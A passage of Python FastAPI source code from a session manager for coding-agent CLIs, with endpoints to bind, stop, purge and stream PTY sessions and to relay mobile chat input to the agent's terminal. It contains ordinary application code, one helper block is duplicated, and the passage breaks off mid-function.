async def bind_session(sid: str, body: BindBody, request: Request):
    """Bind a PTY session to its on-disk JSONL session uuid (B5 fix).

    The reconciler in v1 doesn't auto-bind interactive PTY sessions to their
    underlying JSONL file; this endpoint lets a UI / script set the link
    manually so notifications + events flow correctly.
    """
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    from csm.models import Session
    sm = request.app.state.sessionmaker
    async with sm() as db:
        sess = await db.get(Session, sid)
        if sess is None:
            raise HTTPException(status_code=404, detail="session not found")
        # Prefer new name; fall back to deprecated alias.
        new_id = body.external_session_id or body.claude_session_id
        if not new_id:
            raise HTTPException(
                status_code=400,
                detail="body must include `external_session_id` (or legacy `claude_session_id`)",
            )
        if (sess.agent or "claude") == "codex":
            from csm.modules.session_manager.changes import (
                codex_rollout_session_id,
                find_codex_rollout,
            )

            rollout = await asyncio.to_thread(
                find_codex_rollout,
                settings.codex_sessions_dir,
                external_session_id=new_id,
                cwd=sess.cwd,
                started_at=sess.started_at,
            )
            if rollout is None:
                raise HTTPException(
                    status_code=409,
                    detail=(
                        "cannot bind Codex id without its rollout; retry after "
                        "the thread has written session_meta"
                    ),
                )
            actual_id = await asyncio.to_thread(codex_rollout_session_id, rollout)
            if actual_id != new_id:
                raise HTTPException(
                    status_code=409,
                    detail="Codex rollout session id does not match requested id",
                )
            # Codex identity is atomic: keeping the previous rollout path while
            # replacing only this id is the split-brain state that caused
            # cross-session history and notifications.
            sess.rollout_path = str(rollout)
        sess.external_session_id = new_id
        await db.commit()
        await db.refresh(sess)
    return _serialize(sess)


@router.delete("/{sid}")
async def stop_session(
    sid: str,
    request: Request,
    graceful: bool = True,
    async_: bool = False,
):
    """Stop a session.

    - `async_=false` (default): block until the signal ladder finishes (up to 15s);
      return the final exit_code synchronously.
    - `async_=true` (B3 fix): fire the ladder in a BackgroundTask and immediately
      return 202 `{"accepted": sid}` so the HTTP client doesn't have to wait.
    """
    mgr = _mgr(request)
    if async_:
        from starlette.background import BackgroundTask
        from starlette.responses import JSONResponse

        async def _runner() -> None:
            try:
                await mgr.stop_session(sid, graceful=graceful)
            except Exception:
                pass

        return JSONResponse(
            {"accepted": sid},
            status_code=202,
            background=BackgroundTask(_runner),
        )
    code = await mgr.stop_session(sid, graceful=graceful)
    return {"exit_code": code}


@router.post("/{sid}/kill")
async def kill_session_post(sid: str, request: Request):
    mgr = _mgr(request)
    code = await mgr.kill_session(sid)
    return {"exit_code": code}


@router.post("/purge-history")
async def purge_history_sessions(request: Request) -> dict[str, Any]:
    """Bulk-purge every interactive session in EXITED / CRASHED status.

    Mirrors what the frontend's "history" bucket shows (interactive +
    exited/crashed — see Sessions.vue bucketOf()). Never touches AUTO
    rows (those live in the Automation module) and never touches live
    sessions. Idempotent; returns the count and the ids that were
    purged. Reuses the same cleanup steps as per-sid purge: cascade
    Run.session_id -> NULL, delete notifications, null out any
    `superseded_by` back-pointers, drop the rows, evict from the bus
    dedup state, unlink output files.
    """
    from sqlalchemy import delete as sa_delete
    from sqlalchemy import select as sa_select
    from sqlalchemy import update as sa_update

    from csm.models import Notification, Run
    from csm.models import Session as SessionModel

    mgr = _mgr(request)
    sm = request.app.state.sessionmaker
    async with sm() as db:
        res = await db.execute(
            sa_select(SessionModel.id).where(
                SessionModel.type == SessionType.INTERACTIVE,
                SessionModel.status.in_((SessionStatus.EXITED, SessionStatus.CRASHED)),
            )
        )
        ids = [row for row in res.scalars().all()]
        if not ids:
            return {"purged": 0, "ids": []}
        await db.execute(sa_update(Run).where(Run.session_id.in_(ids)).values(session_id=None))
        await db.execute(sa_delete(Notification).where(Notification.session_id.in_(ids)))
        await db.execute(
            sa_update(SessionModel)
            .where(SessionModel.superseded_by.in_(ids))
            .values(superseded_by=None)
        )
        await db.execute(sa_delete(SessionModel).where(SessionModel.id.in_(ids)))
        await db.commit()

    bus = getattr(request.app.state, "notification_bus", None)
    for sid in ids:
        if bus is not None:
            try:
                bus.evict_session(sid)
            except Exception:
                pass
        try:
            output_path = mgr._output_path(sid)
            await asyncio.to_thread(output_path.unlink, missing_ok=True)
        except Exception:
            pass
    return {"purged": len(ids), "ids": ids}


@router.post("/{sid}/purge")
async def purge_session(sid: str, request: Request):
    """Permanently delete a closed row and its notifications.

    Stopping and deleting are intentionally separate operations. A purge
    request never kills a live process as a side effect.
    """
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    if row.status not in (SessionStatus.EXITED, SessionStatus.CRASHED):
        raise HTTPException(
            status_code=409,
            detail="session is still live; stop it before permanently deleting it",
        )
    from sqlalchemy import delete as sa_delete
    from sqlalchemy import update as sa_update

    from csm.models import Notification, Run
    from csm.models import Session as SessionModel
    sm = request.app.state.sessionmaker
    async with sm() as db:
        await db.execute(sa_update(Run).where(Run.session_id == sid).values(session_id=None))
        await db.execute(sa_delete(Notification).where(Notification.session_id == sid))
        # Cascade-null: any predecessor that pointed at this row via
        # `superseded_by` becomes a dangling pointer once we delete this
        # row. Zero it out so the predecessor re-appears as a resumable
        # history entry instead of a mysteriously grayed-out row.
        await db.execute(
            sa_update(SessionModel)
            .where(SessionModel.superseded_by == sid)
            .values(superseded_by=None)
        )
        await db.execute(sa_delete(SessionModel).where(SessionModel.id == sid))
        await db.commit()
    # Evict any in-memory dedup state so a session id reused later (or
    # simply the residual `_last_new_msg` pointer) can't silently swallow
    # future NEW_MESSAGE events. Non-fatal if the bus isn't wired up
    # (some test harnesses skip it).
    bus = getattr(request.app.state, "notification_bus", None)
    if bus is not None:
        try:
            bus.evict_session(sid)
        except Exception:
            pass
    try:
        output_path = mgr._output_path(sid)
        await asyncio.to_thread(output_path.unlink, missing_ok=True)
    except Exception:
        pass
    return {"purged": sid}


@router.websocket("/events")
async def session_events(websocket: WebSocket):
    """Live session-row changes: `{type: "session.updated", sessions: [...]}`.

    One app-level socket carrying every row, rather than a per-session one:
    the drawer renders all of them and the chat header renders one, and both
    read the same client-side store, so a single stream keeps them from
    disagreeing.

    Each `sessions[]` entry is a PARTIAL row to be merged over whatever the
    client already holds — see `watcher.push_payload` for why it deliberately
    omits `jsonl_present`. A snapshot of the live rows is sent on connect so a
    socket that was down for a while doesn't leave stale rows on screen.

    Declared BEFORE `/{sid}/ws` so `events` is never taken for a session id.
    """
    _require_access_ws(websocket)
    watcher = websocket.app.state.session_watcher
    sink = websocket.app.state.session_sink
    await sink.attach(websocket)
    try:
        await websocket.send_json(
            {"type": "session.snapshot", "sessions": await watcher.snapshot()}
        )
    except Exception:
        sink.detach(websocket)
        return
    try:
        while True:
            # Push-only, but answer the client's heartbeat: it pings while
            # idle and closes the socket if no reply lands, so a silently
            # dropped connection reconnects instead of sitting dead.
            text = await websocket.receive_text()
            if not text:
                continue
            is_ping = text.strip() == "ping"
            if not is_ping:
                try:
                    is_ping = json.loads(text).get("type") == "ping"
                except Exception:
                    is_ping = False
            if is_ping:
                try:
                    await websocket.send_text('{"type": "pong"}')
                except Exception:
                    break
    except Exception:
        pass
    finally:
        sink.detach(websocket)


@router.websocket("/{sid}/ws")
async def attach(websocket: WebSocket, sid: str):
    _require_access_ws(websocket)
    mgr: SessionManager = websocket.app.state.session_manager
    await mgr.attach_websocket(sid, websocket)


# ---- Mobile chat: send a line to stdin + tail structured messages by sid ----
# These turn a regular interactive claude session into a chat surface for the
# mobile client (which has no xterm). They reuse the exact AgentChat machinery
# (JsonlFastTail + message_router + PTY write) but key off the session id
# directly instead of a conversation id. Additive; desktop is unaffected.


def _acp_conversation_id(row: SessionModel) -> str:
    binding = getattr(row, "runtime_binding", None)
    if binding is None or binding.control_kind != ControlKind.ACP.value:
        raise HTTPException(status_code=422, detail="session has no ACP conversation")
    return binding.conversation_id


def _acp_item_json(item) -> dict[str, Any]:
    return {
        "id": item.id, "turn_id": item.turn_id, "parent_item_id": item.parent_item_id,
        "kind": item.kind, "role": item.role, "scope": item.scope,
        "phase": item.phase, "revision": item.revision, "ordinal": item.ordinal,
        "content": item.content, "preview_text": item.preview_text,
        "created_at": iso_utc(item.created_at), "updated_at": iso_utc(item.updated_at),
    }


def _acp_turn_json(turn) -> dict[str, Any]:
    return {
        "id": turn.id, "state": turn.state, "runtime_epoch": turn.runtime_epoch,
        "turn_usage": turn.turn_usage, "raw_usage": turn.raw_usage,
        "created_at": iso_utc(turn.created_at),
        "started_at": iso_utc(turn.started_at), "ended_at": iso_utc(turn.ended_at),
    }


def _acp_change_json(change) -> dict[str, Any]:
    return {
        "stream_seq": change.stream_seq, "type": change.change_type,
        "item_id": change.item_id, "turn_id": change.turn_id,
        "payload": change.payload, "created_at": iso_utc(change.created_at),
    }


def _acp_interaction_json(interaction) -> dict[str, Any]:
    return {
        "id": interaction.id, "binding_id": interaction.binding_id,
        "runtime_epoch": interaction.runtime_epoch, "revision": interaction.revision,
        "kind": interaction.kind, "state": interaction.state,
        "payload": interaction.payload, "created_at": iso_utc(interaction.created_at),
    }


@router.get("/{sid}/conversation/snapshot")
async def acp_conversation_snapshot(
    sid: str, request: Request, before_ordinal: int | None = None,
    limit: int = 100,
):
    row = await _mgr(request).get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    conversation_id = _acp_conversation_id(row)
    store = request.app.state.conversation_store
    try:
        page = await store.history_page(
            conversation_id, before_ordinal=before_ordinal, limit=limit
        )
    except ValueError as exc:
        raise HTTPException(status_code=422, detail=str(exc)) from exc
    pending = await store.pending_interactions(conversation_id)
    commands = await store.recent_commands(conversation_id)
    return {
        "conversation_id": conversation_id,
        "stream_seq": page.stream_seq,
        "items": [_acp_item_json(item) for item in page.items],
        "turns": [_acp_turn_json(turn) for turn in page.turns],
        "next_before_ordinal": page.next_before_ordinal,
        "session_usage": page.session_usage,
        "pending_interactions": [_acp_interaction_json(value) for value in pending],
        "recent_commands": [{
            "id": value.id, "client_msg_id": value.client_msg_id,
            "kind": value.kind, "state": value.state, "payload": value.payload,
            "error": value.error, "runtime_epoch": value.runtime_epoch,
        } for value in commands],
    }


@router.get("/{sid}/conversation/changes")
async def acp_conversation_changes(
    sid: str, request: Request, after: int = 0, limit: int = 500,
):
    row = await _mgr(request).get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    if after < 0:
        raise HTTPException(status_code=422, detail="after must be nonnegative")
    try:
        changes = await request.app.state.conversation_store.changes_after(
            _acp_conversation_id(row), after=after, limit=limit
        )
    except ValueError as exc:
        raise HTTPException(status_code=422, detail=str(exc)) from exc
    return {"changes": [_acp_change_json(change) for change in changes],
            "stream_seq": changes[-1].stream_seq if changes else after}


@router.websocket("/{sid}/conversation/stream")
async def acp_conversation_stream(sid: str, ws: WebSocket):
    _require_access_ws(ws)
    mgr: SessionManager = ws.app.state.session_manager
    row = await mgr.get_session(sid)
    if row is None:
        await ws.close(code=4404)
        return
    try:
        conversation_id = _acp_conversation_id(row)
        after = int(ws.query_params.get("after", "0"))
        if after < 0:
            raise ValueError("after must be nonnegative")
    except (HTTPException, ValueError):
        await ws.close(code=4400)
        return
    await ws.accept()
    store = ws.app.state.conversation_store
    try:
        while True:
            changes = await store.changes_after(conversation_id, after=after)
            if changes:
                await ws.send_json({
                    "type": "changes",
                    "changes": [_acp_change_json(change) for change in changes],
                })
                after = changes[-1].stream_seq
                continue
            try:
                incoming = await asyncio.wait_for(ws.receive_text(), timeout=1.0)
                if incoming == "ping":
                    await ws.send_json({"type": "pong"})
            except TimeoutError:
                pass
    except WebSocketDisconnect:
        return


class _AcpInteractionAnswer(BaseModel):
    revision: int = Field(..., ge=1)
    response: dict[str, Any]


@router.post("/{sid}/conversation/interactions/{interaction_id}/answer")
async def answer_acp_interaction(
    sid: str, interaction_id: str, body: _AcpInteractionAnswer, request: Request,
):
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    _acp_conversation_id(row)
    broker = mgr.acp_broker(sid)
    if broker is None:
        raise HTTPException(status_code=409, detail="ACP interaction is no longer live")
    try:
        answer = await broker.answer(
            interaction_id, revision=body.revision, response=body.response
        )
    except StaleInteraction as exc:
        raise HTTPException(status_code=409, detail=str(exc)) from exc
    except ValueError as exc:
        raise HTTPException(status_code=422, detail=str(exc)) from exc
    await mgr.acp_interaction_answered(sid)
    return _acp_interaction_json(answer)


@router.post("/{sid}/conversation/cancel")
async def cancel_acp_conversation_turn(sid: str, request: Request):
    mgr = _mgr(request)
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    _acp_conversation_id(row)
    runtime = mgr.acp_runtime(sid)
    if runtime is None:
        raise HTTPException(status_code=409, detail="ACP session is not live")
    await runtime.cancel()
    return {"cancel_requested": True}


class _SessionMessageBody(BaseModel):
    text: str = Field(..., min_length=1)
    # Optional client-generated idempotency key. Lets the mobile client safely
    # RETRY a send whose HTTP response was lost on a flaky SSH tunnel: the retry
    # carries the same id, so the backend skips the second PTY write instead of
    # double-typing the prompt into claude.
    client_msg_id: str | None = None
    # When true, `text` is written to the PTY VERBATIM — no trailing-newline
    # strip, no CRLF append, no control-char special-casing. Used by the mobile
    # interactive-choice panel to send raw key sequences (digits, ESC[B down
    # arrow, bare \r) that drive claude's in-terminal pickers (AskUserQuestion /
    # plan approval). A CRLF appended to an arrow-key escape would corrupt it.
    raw: bool = False
    # Codex answers identify the pending request and its current question.
    # This is explicit user intent, not inference from arbitrary user text.
    choice_tool_id: str | None = None
    choice_step: int | None = Field(default=None, ge=0)


# Bounded in-memory dedup of (session_id, client_msg_id). In-memory is enough:
# it only needs to cover the brief retry window; losing it on restart merely
# degrades to at-least-once (the current behavior).
_SEND_DEDUP: OrderedDict[tuple[str, str], None] = OrderedDict()
_SEND_DEDUP_MAX = 1024

# Per-session send lock. The dedup check → write → remember sequence straddles an
# `await write_input`, so without this two concurrent POSTs carrying the SAME
# client_msg_id (a tunnel retry racing a slow-but-not-lost original) both pass
# _send_already_seen before either records → DOUBLE write into the PTY. Serialise
# per session (the PTY is sequential anyway). setdefault is atomic under asyncio's
# single thread; no await between get-or-create and acquire.
_SEND_LOCKS: dict[str, asyncio.Lock] = {}


def _send_lock_for(sid: str) -> asyncio.Lock:
    return _SEND_LOCKS.setdefault(sid, asyncio.Lock())


def _send_already_seen(sid: str, mid: str) -> bool:
    key = (sid, mid)
    if key in _SEND_DEDUP:
        _SEND_DEDUP.move_to_end(key)
        return True
    return False


def _send_remember(sid: str, mid: str) -> None:
    _SEND_DEDUP[(sid, mid)] = None
    while len(_SEND_DEDUP) > _SEND_DEDUP_MAX:
        _SEND_DEDUP.popitem(last=False)




async def _advance_codex_choice(sid: str, body: _SessionMessageBody, request: Request) -> dict | None:
    sm = request.app.state.sessionmaker
    async with sm() as db:
        fresh = await db.get(SessionModel, sid)
        pc = fresh.pending_choice if fresh else None
        if pc and pc.get("tool_id") == body.choice_tool_id and pc.get("step", 0) == body.choice_step:
            next_step = body.choice_step + 1
            if next_step < len(pc.get("input", {}).get("questions", [])):
                fresh.pending_choice = {**pc, "step": next_step}
            else:
                queued = pc.get("queued", [])
                fresh.pending_choice = {**queued[0], "queued": queued[1:]} if queued else None
                if fresh.status == SessionStatus.WAITING_INPUT:
                    fresh.status = (SessionStatus.WAITING_INPUT if any(q.get("isBlocking") for q in queued)
                                    else SessionStatus.RUNNING)
            await db.commit()
        return fresh.pending_choice if fresh else None


@router.post("/{sid}/message")
async def send_session_message(
    sid: str, body: _SessionMessageBody, request: Request
):
    """Write a line of user text to a live session's PTY stdin.

    Mirrors POST /api/agents/conversations/{cid}/messages but keyed by session
    id. CRLF is load-bearing: the TTY driver needs the \\r to submit the prompt.
    Idempotent when the client supplies `client_msg_id` (safe tunnel retries).
    """
    mgr: SessionManager = request.app.state.session_manager
    row = await mgr.get_session(sid)
    if row is None:
        raise HTTPException(status_code=404, detail="session not found")
    binding = getattr(row, "runtime_binding", None)
    if binding is not None and binding.control_kind == ControlKind.ACP.value:
        if body.raw or body.choice_tool_id or body.choice_step is not None:
            raise HTTPException(status_code=422, detail="ACP messages require plain text; use the interaction API for answers")
        if not body.client_msg_id:
            raise HTTPException(status_code=422, detail="ACP messages require client_msg_id")
        if not body.text.strip():
            raise HTTPException(status_code=422, detail="ACP message cannot be blank")
        if mgr.acp_runtime(sid) is None:
            raise HTTPException(status_code=409, detail="ACP session is not live")
        try:
            receipt = await mgr.submit_acp_prompt(
                sid, body.text, client_msg_id=body.client_msg_id
            )
        except IdempotencyConflict as exc:
            raise HTTPException(status_code=409, detail=str(exc)) from exc
        except (AcpProcessExited, RuntimeIdentityError, ValueError) as exc:
            raise HTTPException(status_code=409, detail=str(exc)) from exc
        return {"sent": sid, "accepted": True, **receipt}
    chunks: list[bytes]
    if body.raw:
        # Verbatim key sequence (interactive-picker driving) — no framing.
        chunks = [body.text.encode("utf-8", errors="replace")]
    else:
        text = body.text.rstrip("\n")
        # CRLF is load-bearing for prose (the TTY driver needs \r to submit the
        # prompt), but a bare control byte — e.g. Ctrl-C (\x03) from the
        # interrupt button — must reach the PTY as-is. Appending CRLF to \x03
        # sends 0x03 0x0d 0x0a, which submits a stray blank line to the REPL
        # right after the SIGINT. So skip the CRLF when the payload is entirely
        # C0 control chars.
        if text and all(ord(c) < 0x20 for c in text):
            chunks = [text.encode("utf-8", errors="replace")]
        else:
            # Prose framing is per-CLI, NOT a universal `text + CRLF`: codex's
            # TUI silently drops a burst carrying text and Enter together, and
            # claude reads a long burst as a paste and never acts on the
            # trailing CR. Both need more than one write's worth of shape, so
            # ask the adapter for the whole sequence rather than assuming.
            chunks = mgr.frame_prose_sequence(row.agent, text)
    # Hold the per-session lock across dedup-check → write → remember so a
    # concurrent retry with the same client_msg_id can't slip past the check
    # while the first write is in flight and double-type into the PTY.
    async with _send_lock_for(sid):
        # Dedup a retried send BEFORE writing — the first attempt may have
        # written successfully and only lost its response on the tunnel.
        if body.client_msg_id and _send_already_seen(sid, body.client_msg_id):
            if body.choice_tool_id:
                pending = await _advance_codex_choice(sid, body, request)
                return {"sent": sid, "deduped": True, "pending_choice": pending}
            return {"sent": sid, "deduped": True}
        if body.choice_tool_id:
            row = await mgr.get_session(sid)
            pc = getattr(row, "pending_choice", None)
            if (row is None or row.agent != "codex" or not pc
                    or pc.get("tool_id") != body.choice_tool_id
                    or pc.get("step", 0) != body.choice_step):
                raise HTTPException(status_code=409, detail="question changed; refresh before answering")
            questions = pc.get("input", {}).get("questions", [])
            if not isinstance(questions, list) or body.choice_step >= len(questions):
                raise HTTPException(status_code=409, detail="question no longer available")
            options = questions[body.choice_step].get("options") or []
            if options:
                if not body.raw or body.text not in [str(i + 1) for i in range(min(9, len(options)))]:
                    raise HTTPException(status_code=422, detail="invalid question option")
            elif body.raw:
                raise HTTPException(status_code=422, detail="freeform answers require text framing")
        written, total = await mgr.write_input_sequence(sid, chunks)
        if written <= 0:
            raise HTTPException(status_code=409, detail="session not live")
        if written < total:
            # The PTY buffer filled and the CLI didn't drain it before
            # PtyHandle.write's 5s deadline. This used to return 200: the
            # submit CR sits at the END of the payload, so a truncated write
            # always loses it, and the phone reported "sent" for a message that
            # provably never submitted. Deliberately NOT remembering the
            # idempotency key — the send didn't complete, so a retry has to be
            # allowed through rather than being deduped into silence.
            raise HTTPException(
                status_code=503,
                detail=(
                    f"PTY accepted only {written}/{total} bytes — the agent is "
                    "not reading its input. Message not submitted; the "
                    "composer may hold a partial line."
                ),
            )
        # Record only AFTER a fully successful write, so a 409 (not live) and a
        # 503 (short write) both stay retryable.
        if body.client_msg_id:
            _send_remember(sid, body.client_msg_id)
        if body.choice_tool_id:
            # Persist the explicitly submitted question cursor. A receipt from
            # request_user_input_async cannot provide this identity itself.
            pending = await _advance_codex_choice(sid, body, request)
            return {"sent": sid, "pending_choice": pending}
    return {"sent": sid}


async def _transcript_path_for(row) -> Path | None:
    """Resolve a session's transcript file, whichever CLI produced it.

    Claude writes one JSONL per conversation under `claude_projects_dir`;
    codex writes a `rollout-*.jsonl` under `codex_sessions_dir`, whose path is
    recorded on the row at post-spawn-bind time (falling back to a scan when
    the column is empty or stale). Everything downstream of this function is
    agent-agnostic: `route_record()` normalises both shapes into the same chat
    envelope. Mirrors the resolution `_load_edits_for_session` already uses.

    Returns None when the transcript isn't on disk yet — the caller should
    treat that as retryable, not terminal.
    """
    from csm.modules.session_manager.changes import find_codex_rollout

    # Callers gate on Capability.TRANSCRIPT first, so this only ever sees
    # transcript-bearing adapters; the split below is file-layout convention.
    agent = (getattr(row, "agent", "claude") or "claude")
    if agent == "codex":
        if row.rollout_path:
            candidate = Path(row.rollout_path)
            try:
                if candidate.is_file():
                    return candidate
            except OSError:
                pass
        return await asyncio.to_thread(
            find_codex_rollout,
            settings.codex_sessions_dir,
            external_session_id=row.external_session_id,
            cwd=row.cwd,
            started_at=row.started_at,
        )
    if not row.external_session_id:
        return None
    try:
        return conversation_jsonl_path(
            settings.claude_projects_dir, row.cwd, row.external_session_id
        )
    except Exception:
        return None


# Chat requires a transcript for `route_record()` to normalise, so the
# predicate is `Capability.TRANSCRIPT` rather than a name list (this was
# `_CHATTABLE_AGENTS = ("claude", "codex")`). An adapter that can only be
# given a PTY declares no capabilities and is refused here, so the client
# falls back to the terminal view instead of sitting on a socket that will
# never emit.

# Longest snippet kept per rail node. Enough for the tap preview; the client
# never renders more than one line of it.
_NODE_TEXT_CHARS = 90
# Ceiling on rail nodes shipped. A transcript with more human turns than this
# would make a rail of unclickable dots anyway, so the newest are the useful
# ones. Bounds the frame at roughly 200KB worst case.
_NODE_INDEX_MAX = 2000


def _user_message_index(events: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Index of every human-typed message across the WHOLE transcript.

    Feeds the mobile jump rail. `i` indexes the same `events` array the
    history frame's `offset` addresses, so the client can tell which nodes
    are already loaded and page back to reach the rest.

    Machine-filed role-"user" records are dropped here (they are never
    something the human said, so no surface wants them); slash commands stay
    in and are filtered client-side, where that rule already lives.
    """
    out = [
        {"i": i, "text": (e.get("text") or "")[:_NODE_TEXT_CHARS], "ts": e.get("ts")}
        for i, e in enumerate(events)
        if e.get("type") == "user_message" and not e.get("injected")
    ]
    return out[-_NODE_INDEX_MAX:]

# Longest snippet kept per rail node. Enough for the tap preview; the client
# never renders more than one line of it.
_NODE_TEXT_CHARS = 90
# Ceiling on rail nodes shipped. A transcript with more human turns than this
# would make a rail of unclickable dots anyway, so the newest are the useful
# ones. Bounds the frame at roughly 200KB worst case.
_NODE_INDEX_MAX = 2000


def _user_message_index(events: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Index of every human-typed message across the WHOLE transcript.

    Feeds the mobile jump rail. `i` indexes the same `events` array the
    history frame's `offset` addresses, so the client can tell which nodes
    are already loaded and page back to reach the rest.

    Machine-filed role-"user" records are dropped here (they are never
    something the human said, so no surface wants them); slash commands stay
    in and are filtered client-side, where that rule already lives.
    """
    out = [
        {"i": i, "text": (e.get("text") or "")[:_NODE_TEXT_CHARS], "ts": e.get("ts")}
        for i, e in enumerate(events)
        if e.get("type") == "user_message" and not e.get("injected")
    ]
    return out[-_NODE_INDEX_MAX:]


@router.websocket("/{sid}/messages")
async def session_message_stream(ws: WebSocket, sid: str, subagent: str | None = None):
    """Structured chat message stream for a session.

    Tails the session's own transcript and emits the same envelope as the
    agent conversation WS (session_status / history / per-line events).
    Read-only: sending goes through POST /api/sessions/{sid}/message.

    `?subagent=<agentId>` streams one of the session's SUBAGENTS instead.
    Named `subagent` and not `agent` because `agent` already means "which CLI"
    everywhere in this file — `Session.agent`, `_agent_supports()` — and the
    first cut of this shadowed that local, silently resolving every request to
    `agent-claude.jsonl`. A
    subagent is a transcript, not a session — it has no pid, cannot be sent to
    and cannot be resumed — so it gets a query parameter here rather than a
    Session row of its own, which would mean teaching every lifecycle hook that
    some sessions have no process behind them. Everything below the path
    resolution is a function of `path` alone, so the history cache, the
    400-event tail, `load_history` paging and the jump rail all come free.

    Works for claude and codex alike — `route_record()` dispatches on record
    shape and returns one schema for both, so only the file lookup differs
    (see `_transcript_path_for`). Codex chat is narrower than claude's: its
    rollout surfaces user messages and each turn's final reply, but no
    tool-call progress (see `_route_codex_record`).
    """
    _require_access_ws(ws)
    await ws.accept()
    mgr: SessionManager = ws.app.state.session_manager
    row = await mgr.get_session(sid)
    if row is None:
        await ws.send_json({"type": "error", "detail": "session not found"})
        await ws.close(code=4404)
        return
    agent = (row.agent or "claude")
    if agent == "opencode" and row.external_session_id:
        binding = getattr(row, "runtime_binding", None)
        if binding is None or binding.control_kind == "pty":
            if subagent:
                await ws.send_json({"type": "error", "detail": "OpenCode subagent selection is not supported"})
                await ws.close(code=4400)
                return
            from csm.api.opencode_history import stream_history

            await stream_history(ws, mgr, row)
            return
    if not _agent_supports(ws.app, agent, Capability.TRANSCRIPT):
        await ws.send_json(
            {"type": "error", "detail": f"chat not supported for agent {agent!r}"}
        )
        await ws.close(code=4500)
        return
    # A freshly-spawned session often has no external_session_id yet — claude
    # writes its first JSONL a few hundred ms to a few seconds after spawn, and
    # codex only becomes bindable once post_spawn_bind finds its rollout;
    # reconciliation is also only partial in v1. A terminal 4500 here made the
    # mobile client permanently give up on a session that was about to become
    # chattable ("open a session → instant error"). Instead wait, bounded,
    # keeping the socket open and answering the client's heartbeat, until the id
    # appears.
    path = await _transcript_path_for(row)
    if path is None:
        # No transcript yet. The two CLIs differ sharply in when one appears:
        # claude writes its JSONL within seconds of spawn, whereas codex
        # registers NOTHING — no rollout, no thread row, hence no id — until
        # the first user turn. An idle codex parked on its splash screen can
        # sit there for hours.
        #
        # Treating that as an error made a perfectly usable session look
        # broken: open it on mobile and you got "waiting" then "disconnected",
        # indistinguishable from "codex is unsupported", when all it needed
        # was a first message. So while the session is LIVE, don't give up.
        # Announce an explicit `empty` status the client can render as an
        # empty chat with a composer — sending is a separate POST and works
        # with no transcript at all — keep answering heartbeats, and slip
        # into history+tail the moment a transcript shows up. Only a session
        # that already ended without one can never produce it; that case
        # stays bounded and closes retryable.
        live = row.status not in (SessionStatus.EXITED, SessionStatus.CRASHED)
        await ws.send_json(
            {
                "type": "session_status",
                "status": "empty" if live else "waiting",
                "external_session_id": row.external_session_id,
                "detail": (
                    "no transcript yet — send a message to start"
                    if live
                    else "session ended without a transcript"
                ),
            }
        )
        # Wall-clock deadline, NOT a per-timeout counter: a client that sends a
        # frame more often than once/sec (heartbeat, or a chatty reconnect) would
        # keep resetting a receive_text() timeout and never advance a tick-based
        # counter → the "bounded" wait would run unbounded. monotonic() is immune
        # to that regardless of client behavior. `None` = wait indefinitely,
        # which is safe: the loop still exits on disconnect.
        deadline = None if live else time.monotonic() + 30.0
        while True:
            if deadline is not None and time.monotonic() >= deadline:
                break
            try:
                msg = await asyncio.wait_for(ws.receive_text(), timeout=1.0)
                if msg == "ping":
                    await ws.send_json({"type": "pong"})
            except TimeoutError:
                pass
            except WebSocketDisconnect:
                return
            row = await mgr.get_session(sid)
            if row is None:
                await ws.close(code=4404)
                return
            # Only pay for path resolution once the row shows a binding —
            # for codex that means a filesystem scan, and re-running it every
            # second against an unbound session is pure waste (it provably
            # finds nothing until codex has written something).
            if row.external_session_id or getattr(row, "rollout_path", None):
                path = await _transcript_path_for(row)
                if path is not None:
                    break
            if deadline is None and row.status in (
                SessionStatus.EXITED, SessionStatus.CRASHED
            ):
                # Ended while we waited — stop waiting forever, but give the
                # final flush a moment to land.
                deadline = time.monotonic() + 5.0
        if path is None:
            # Retryable, not permanent: reconciliation may merely be lagging.
            await ws.send_json(
                {"type": "error", "detail": "session not ready yet, retrying"}
            )
            await ws.close(code=4503)
            return

    # Swap in a subagent's transcript. Deliberately AFTER the wait loop above:
    # a subagent cannot exist before its parent has a transcript, so reusing
    # that wait costs nothing and removes a second readiness path.
    subagent_id = (subagent or "").strip()
    if subagent_id:
        try:
            sub_path = subagent_transcript(path, subagent_id)
        except ValueError:
            # The id is interpolated into a path, so a malformed one is
            # refused rather than resolved.
            await ws.send_json({"type": "error", "detail": "bad agent id"})
            await ws.close(code=4400)
            return
        if not sub_path.is_file():
            # Permanent, unlike 4503 above: every one of the 328 launches in
            # the local corpus has its file on disk from the moment it is
            # announced, so a missing one is a wrong id, not a slow write.
            await ws.send_json(
                {"type": "error", "detail": "subagent transcript not found"}
            )
            await ws.close(code=4404)
            return
        path = sub_path

    await ws.send_json(
        {
            "type": "session_status",
            "status": row.status.value,
            "external_session_id": row.external_session_id,
            "claude_session_id": row.external_session_id,
            "jsonl_path": str(path),
            # A picker belongs to the session, so it must not follow the user
            # into a subagent screen that has no way to answer it.
            "pending_choice": (
                None if subagent_id else getattr(row, "pending_choice", None)
            ),
        }
    )

    send_lock = asyncio.Lock()

    def _client_gone(e: BaseException) -> bool:
        # A send that fails because the client already closed (clean 1005 /
        # WebSocketDisconnect / any ConnectionClosed*) is a benign race, not a
        # fault — logging it at ERROR with a full traceback spammed csm.log.
        return isinstance(e, WebSocketDisconnect) or "ConnectionClosed" in type(e).__name__

    async def on_event(event: dict) -> None:
        async with send_lock:
            try:
                await ws.send_json(event)
            except Exception as e:
                if _client_gone(e):
                    log.debug("session ws send skipped for %s (client gone): %r", sid, e)
                else:
                    log.exception("session ws send failed for %s", sid)

    # Full parsed history (cached across reconnects by mtime/size), but ship only
    # the TAIL so a 10-25MB transcript doesn't blast one multi-MB frame down a
    # slow tunnel (which used to drop and trigger a reconnect). Older pages load
    # on demand via a {"type":"load_history","before":<offset>} client message.
    HISTORY_TAIL = 400
    HISTORY_PAGE = 200
    events, parsed_offset = await get_history(path)
    total = len(events)
    first = max(0, total - HISTORY_TAIL)
    async with send_lock:
        try:
            await ws.send_json({
                "type": "history",
                "events": events[first:],
